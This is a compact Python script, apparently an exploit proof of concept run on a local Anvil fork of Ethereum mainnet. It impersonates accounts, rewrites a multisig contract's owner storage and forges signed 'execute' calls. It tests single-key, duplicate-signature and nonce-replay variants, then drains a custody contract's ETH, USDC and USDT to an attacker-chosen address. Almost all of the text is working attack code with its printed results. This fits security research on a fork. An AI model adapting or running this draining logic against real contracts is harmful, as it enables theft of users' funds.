import sys,json,urllib.request; sys.path.insert(0,'.')  # q.py: keccak, encode and a node reader
from q import k,encode,decode,keccak
from eth_keys import keys
def L(m,*p):
    r=json.loads(urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:8599',json.dumps(dict(jsonrpc='2.0',id=1,method=m,params=list(p))).encode(),{'content-type':'application/json'}),timeout=60).read()); return r['result'] if 'result' in r else r['error']
H=lambda b:keccak.new(digest_bits=256,data=b).digest(); m=lambda a,s:'0x'+H(bytes.fromhex(a[2:].rjust(64,'0'))+s.to_bytes(32,'big')).hex()
W=lambda x:f'{x:064x}'; ad=lambda a:a[2:].rjust(64,'0'); one='0x'+W(1)
K=[keys.PrivateKey(bytes([i])*32) for i in(7,8)]; TA=[x.public_key.to_address() for x in K]
ST='0x'+'99'*20; TO='0x'+'ba'*20; PR='0x4c2f150fc90fed3d8281114c2349f1906cde5346'
for a in(ST,PR): L('anvil_impersonateAccount',a)
L('anvil_setBalance',ST,hex(10*10**18))
def tx(f,to,d,v=0):
    h=L('eth_sendTransaction',{'from':f,'to':to,'data':d,'value':hex(v),'gas':hex(1000000)})
    if not isinstance(h,str): return h
    import time
    for i in range(40):
        r=L('eth_getTransactionReceipt',h)
        if r: return r
        time.sleep(.5)
    raise SystemExit('no receipt '+h)
bal=lambda a:int(L('eth_getBalance',a,'latest'),16)/1e18

def rl(x):
    if isinstance(x,list): b=b''.join(rl(y) for y in x); return pre(b,0xc0)
    return x if len(x)==1 and x[0]<128 else pre(x,0x80)
def pre(b,o): 
    if len(b)<56: return bytes([o+len(b)])+b
    l=len(b).to_bytes((len(b).bit_length()+7)//8,'big'); return bytes([o+55+len(l)])+l+b
I=lambda n:n.to_bytes((n.bit_length()+7)//8,'big')
sel=lambda x:bytes.fromhex(k(x)[:8]); cl=lambda to,d,f=ST:L('eth_call',{'from':f,'to':to,'data':d},'latest')
M='0x9188db2825bd0ad76a2ba3aba21274428dc696e5'; C='0x1ce24ad9908a0964acc91b8edbd104dd6f9ffac4'; UC='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48'; UT='0xdac17f958d2ee523a2206206994597c13d831ec7'
KS=sorted(K,key=lambda x:int(x.public_key.to_address(),16))
def ex(inner,ks,frm=ST,to=C,nonce_of=None):
    fn=int(cl(M,'0x'+k('fullNonce(address)')[:8]+ad(nonce_of or frm)),16)
    raw=rl([I(fn),I(500*10**9),I(500000),bytes.fromhex(to[2:]),b'',inner,I(1),b'',b'']); h=H(raw); sg=[x.sign_msg_hash(h) for x in ks]
    return '0x'+(sel('execute(uint8[],bytes32[],bytes32[],bytes)')+encode(['uint8[]','bytes32[]','bytes32[]','bytes'],[[g.v+27 for g in sg],[g.r.to_bytes(32,'big') for g in sg],[g.s.to_bytes(32,'big') for g in sg],raw])).hex()
bE=int(L('eth_getBalance',C,'latest'),16); tb=lambda t,a:int(cl(t,'0x70a08231'+ad(a)),16)
W1=sel('withdraw(address[],uint256[])')+encode(['address[]','uint256[]'],[[TO],[bE]])
print('custody holds',bE/1e18,'ETH',tb(UC,C)/1e6,'USDC',tb(UT,C)/1e6,'USDT')
print('direct withdraw by a stranger',str(cl(C,'0x'+W1.hex()))[:120])
print('real owners listed',str(cl(M,ex(W1,KS)))[:120])
for a in TA: L('anvil_setStorageAt',M,m(a,0),one)
print('one key',str(cl(M,ex(W1,KS[:1])))[:140]); print('one key twice',str(cl(M,ex(W1,[KS[0],KS[0]])))[:140]); print('nonce of the relayer, sent by the stranger',str(cl(M,ex(W1,KS,nonce_of='0xa4c542fc03ab644b35d0ef51bc3c58380f78b7c5')))[:260])
b0=bal(TO); r=tx(ST,M,ex(W1,KS)); print('ETH',r.get('status') if 'status' in r else r,'paid',bal(TO)-b0,'left',bal(C))
for n,t in(('USDC',UC),('USDT',UT)):
    v=tb(t,C); r=tx(ST,M,ex(sel('withdrawToken(address,address[],uint256[])')+encode(['address','address[]','uint256[]'],[t,[TO],[v]]),KS)); print(n,r.get('status') if 'status' in r else r,'paid',tb(t,TO)/1e6,'left',tb(t,C))
